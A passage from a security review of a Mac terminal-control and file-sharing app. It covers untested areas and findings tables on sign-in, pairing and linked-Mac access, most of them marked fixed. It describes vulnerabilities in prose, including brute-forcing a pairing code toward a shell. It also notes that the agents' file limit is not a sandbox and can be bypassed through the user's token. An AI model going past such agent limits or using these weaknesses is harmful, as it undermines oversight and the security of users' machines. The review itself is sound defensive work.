- **Space:** offers over the limit are refused, and two can't both take the last of it.
- **Peers:** with `share` off every call is refused; with it on only list, search, manifest, push, job and stop run. A peer can't reach a third Mac through the hub. `share off` takes effect at once.
- **Agents:** `/api/files` isn't reachable over TCP by any variant of the path, needs the hook secret on the Unix socket, and refuses send, delete and answer.

The agent limit belongs to the `claudetrol-files` command and `/api/files`. It is not a sandbox: a program running as the user can read the token, sign in to `/ws` and do anything the app can.

### 9.5 Not tested

- Real devices: an iPhone, Safari, the real LocalSend app, a second Mac, a real network, real multicast and the macOS Local Network permission. It isn't known whether LocalSend opens more than 16 upload connections, which would now be dropped.
- Real Spotlight (hit counts, timing), and folders under iCloud Drive, macOS privacy protection, or on external and network volumes.
- The real cloudflared, a server signalled during an active transfer, and a really full disk.
- The web app against a peer's rebuilt panes, and `files:install` against a real home folder.
- Reasoned about only: received files are likely saved without the quarantine attribute; a linked folder that the user or an agent places in the inbox would be followed; and nothing but Cancel stops an accepted sender from holding its space reservation by sending very slowly.

## 10. Round 5: the planned fixes, and the new sign-in (2026-12-28)

### 10.1 Scope and who checked what

- **Sign-in (F18, F21):** the button, the loopback key and the Origin's scheme ([signin.ts](../server/src/signin.ts), [request.ts](../server/src/request.ts), [auth.ts](../server/src/auth.ts), [key.ts](../web/src/data/key.ts); P17). Reviewed independently, and the fixes for F100–F106 were re-checked by the reviewer. The review's browser run used the Vite dev server; the author also ran the built app in headless Chrome.
- **F20, tmux before 3.0, the poller test and the hook trim** (P18): the author's tests, and a read by the coordinator, who is not independent of the plan these changes come from. **No independent review.**

### 10.2 What changed, and what it doesn't do

- **tmux:** the server exits with one line when `tmux -V` reports a release before 3.0. A version it can't read or parse is let through.
- **Hook:** with `jq`, only the event name, session id and message are sent to the server. Without it, or if it fails, the whole body is sent as before. A `jq` that hung would stall that one background post. The installed copy changes only after `npm run hooks:install`.
- **History and screens:** see P18. A live screen cut to 4 MiB has no note in the app. A hub can't stop a capture on its peer, its phones' requests for that Mac run one after another, and a reply that arrives after the 20 s timeout can be taken for the next request for the same pane. A history request that waited its turn shows the pane as it is when it runs, so it can include the effect of input sent after it. A capture over 64 MiB still fails and leaves the last screen.
- **Sign-in:** `/api/memes*` still accepts the cookie alone. A sign-in by this Mac's name or IP with `--host 0.0.0.0` gets no key. A hub older than this can't connect to a newer peer through a loopback URL. A `?token=` sign-in on this Mac leaves the key in the browser's history.

### 10.3 Not tested

A real iPhone, Safari, the real Cloudflare tunnel (and so what it sends as `x-forwarded-proto`), a second Mac, a slow real network, a real tmux older than 3.0, and a machine without `jq` (simulated).

### 10.4 Findings from the review of the sign-in

None lets anyone in without a sign-in.

| # | Severity | Status | Finding |
|---|---|---|---|
| F100 | Low | Fixed | Any link to the app with `#k=…` replaced the stored key, which signed this Mac out until a new sign-in. A key from the address is now saved only after `/api/session` accepts it. Phones have no key and weren't affected. |
| F101 | Low | Fixed | "Sign out" reported success while the session stayed live, when the app's key was missing or wrong. It now gets 409, and the app says so. |
| F102 | Low | Fixed | Some behavior could break with the tests still passing: the call that takes the key at startup, not counting a live cookie on `/ws`, the length cap on the subprotocol header, and two details of the button's script. Tests cover these now. |
| F103 | Info | Open | After Vite stops, whatever serves its port next can read the key stored for that origin, receives the cookie, and can use both until the session ends. From reading. |
| F104 | Info | Fixed | `POST /auth` kept reading a body after answering 413. A body still being sent a second later is now cut off. One condition of that cut-off (only when the body is unfinished) has no test. |
| F105 | Info | Fixed (less likely) | On a very slow link, the sign-in page's timeout can use up a code without signing in. The timeout is now 60 s, so this is less likely, not impossible. From reading. |
| F106 | Info | Fixed for code sign-ins | The browser's history kept the address with the key. The sign-in page now stores the key itself; a `?token=` sign-in still leaves it there. |
| F107 | Info | Open | If a browser let `sessionStorage` be read but not cleared, the session check would retry without end after a key from the address was refused. Forced in a test; no browser is known to do it. Retrying only once would fix it. |

## 11. Round 6: the Devices screen and adding Macs (2026-12-28)

### 11.1 Scope and who checked what

The code of P19, P20 and P21 at commit `49ce075`, compared with `main`. Two reviewers who hadn't written it read it independently, one the pairing exchange, discovery and beacon, the other everything else: `/auth/link`, sessions, `peers.json`, adding Macs while the server runs, the setup page and `npm run panel`. They read the code and ran nothing. The author then wrote a test for each of F108–F114, which failed before the fix (F113's was written after it). The same reviewers re-checked those fixes. What they still found (the transfers in F109, and F115) was fixed after that, with tests, and **not re-checked**.

### 11.2 Findings

| # | Severity | Status | Finding |
|---|---|---|---|
| F108 | Medium | Fixed | **The pairing code could be tried again and again, unseen.** The asker learns this Mac's six digits before the people compare them. It could give up and ask again at once from another address, without anything on the screen but a flicker, until they equalled the code on the other Mac. For somebody in the middle on the same network that made one try in a million into thousands per minute, and ends in a shell if the person then taps **Allow**. An attempt that got as far as a code and ends without a "Don't allow" here now closes the screen, says why, and needs a tap to start again. The price: anyone on the network can make an attempt fail. |
| F109 | Medium | Fixed | **A Mac that was allowed to show this one also got the Macs that this one shows:** their panes, and typing into them. It was only kept from showing them by its own code. A linked session now gets this Mac's panes, events and files only. The re-check found that transfers with a third Mac still named it and its files; those are left out now too. A shell on this Mac can read its link keys, so this stops the silent way, not somebody who uses the terminals to go further. |
| F110 | Medium | Fixed | A linked Mac's request for the device list was refused, but it then got every change to it: devices, the tunnel's host, linked Macs, and the pairing code on the screen. |
| F111 | Medium | Fixed | Sign-in links that a device had made stayed valid for up to 10 minutes after it was signed out, so it could come back. They end with its session now, on whichever of its sockets they were made. |
| F112 | Low | Fixed | "Allow" didn't say for which code. Had the question changed while the tap was on its way, it would have counted for the new one. It now carries the code the person saw. |
| F113 | Low | Partly fixed | With file sharing on, a linked Mac could offer its files under the name of another Mac. It now goes by the name it was paired under. That name is still its own choice, shown when it's allowed, so two can have the same one. |
| F114 | Low | Fixed | A newly added Mac that claimed the address of one already in the panel took over its name and its permission to read files. Nothing is taken over now, so after pairing a Mac again, `npm run peer -- share` has to be repeated. |
| F115 | Info | Fixed | The check for linked sessions didn't see one that was being replaced by a new sign-in, for 30 s. Replacing it takes a valid code or the token, so nothing was gained. |

### 11.3 What held up

- **The exchange:** the commitment comes before the nonces; the digits and keys cover both keys, nonces and names; a second nonce, replayed, reordered and reflected messages are refused; low-order keys are refused; nothing is saved without a yes from this Mac's person on that very attempt.
- **The listener** is gone when the screen closes, refuses anything with an `Origin`, and takes callers from local networks only.
- **`/auth/link`:** the MAC is checked before anything changes, and covers the operation, link, host, time, nonce and address. The direction can't be turned around. Whoever gets an old tunnel address can neither use nor answer what arrives there.
- **New addresses** need the link's key and a newer time, and must be a quick tunnel or a private address.
- **Removing** a Mac or device ends its sessions and open sockets at once.
- **The setup page:** no shell is involved, and the one-time link isn't in the process list.

### 11.4 Not tested

Two real Macs, a real tunnel between them, Safari, a VPN, and networks that filter multicast. The author ran two servers on one Mac, with real multicast and a simulated tunnel: pairing, refusing, typing, both kinds of restart, removing, and both adding each other.
